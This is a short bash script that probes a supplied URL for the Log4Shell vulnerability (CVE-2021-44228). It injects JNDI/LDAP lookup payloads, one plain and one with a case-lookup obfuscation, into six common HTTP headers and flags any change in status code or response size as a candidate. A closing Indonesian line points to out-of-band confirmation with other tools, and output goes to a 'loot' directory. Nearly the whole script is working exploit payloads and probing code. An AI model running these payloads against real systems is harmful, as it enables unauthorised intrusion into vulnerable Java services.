#!/usr/bin/env bash
set -u; U=${1:?url}; L=${WY_LOOT:-${WY_T:-/tmp/delen}/loot}; mkdir -p "$L"
B0=$(curl -sk -m 15 -o /dev/null -w '%{http_code} %{size_download}' "$U" 2>/dev/null)
J='${jndi:ldap://127.0.0.1:1389/a}'
J2='${${lower:j}ndi:ldap://127.0.0.1:1389/a}'
for Hd in X-Api-Version User-Agent Referer X-Forwarded-For Accept-Language X-Requested-With; do
  C=$(curl -sk -m 15 -o /dev/null -w '%{http_code} %{size_download}' -H "$Hd: $J" -H "X-Wy-Jndi: $J2" "$U" 2>/dev/null)
  if [ "$C" != "$B0" ]; then echo "LOG4SHELL $Hd ($B0 -> $C)"; else echo "-    $Hd"; fi
done
echo "JNDI: beda respons = kandidat; konfirmasi OOB pakai interactsh/nuclei CVE-2021-44228"
